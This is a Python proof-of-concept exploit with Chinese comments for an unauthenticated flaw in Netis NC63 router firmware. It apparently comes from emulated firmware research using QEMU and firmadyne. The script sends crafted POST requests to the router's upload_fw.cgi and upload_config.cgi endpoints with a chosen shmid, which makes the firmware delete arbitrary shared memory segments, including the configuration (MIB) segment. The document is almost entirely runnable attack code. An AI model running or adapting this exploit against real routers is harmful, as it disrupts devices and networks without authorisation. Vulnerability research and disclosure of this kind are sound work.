#!/usr/bin/env python3
# FIND-0011 PoC — Netis NC63 V3.0.0.3327 未认证销毁任意 System V 共享内存段
# 入口: POST /cgi-bin/upload_fw.cgi（或 upload_config.cgi）  body: shmid=<N>&size=<M>
# 原理: FUN_004144dc 把请求参数 shmid 直接交给 shmat()/shmctl(shmid, IPC_RMID, 0)
#
# 用法:
#   python3 poc_find0011_shm_destroy.py <shmid> [target_host] [port]
#   python3 poc_find0011_shm_destroy.py --mib   # 由客户机内 /proc/sysvipc/shm 提示如何取 MIB 段 ID
#
# 取证（在 QEMU 客户机内，经串口调试 shell）：
#   /firmadyne/busybox cat /proc/sysvipc/shm     # 记录段 ID 与字节数
#   （触发后再执行一次，目标段应消失）
import socket
import sys

args = [a for a in sys.argv[1:] if not a.startswith('--')]
if not args or '--mib' in sys.argv:
    print(__doc__)
    print("提示: MIB 段通常是与 apmib 相关的最大段；用 /proc/sysvipc/shm 对比触发前后。")
    sys.exit(0)

shmid = args[0]
host = args[1] if len(args) > 1 else "127.0.0.1"
port = int(args[2]) if len(args) > 2 else 19080

body = f"shmid={shmid}&size=1".encode()
for path in ("upload_config.cgi", "upload_fw.cgi"):
    req = (f"POST /cgi-bin/{path} HTTP/1.0\r\nHost: {host}\r\n"
           "Content-Type: application/x-www-form-urlencoded\r\n"
           f"Content-Length: {len(body)}\r\n\r\n").encode() + body
    s = socket.create_connection((host, port), timeout=25)
    s.sendall(req)
    out = b""
    try:
        while True:
            c = s.recv(4096)
            if not c:
                break
            out += c
    except socket.timeout:
        pass
    s.close()
    print(f"[{path}] shmid={shmid} -> {out[-120:]!r}")
print("若响应为 [\"130\"]/[\"1\"]/[\"SUCCESS\"] 之一，请在客户机内复查 /proc/sysvipc/shm 确认段已消失。")
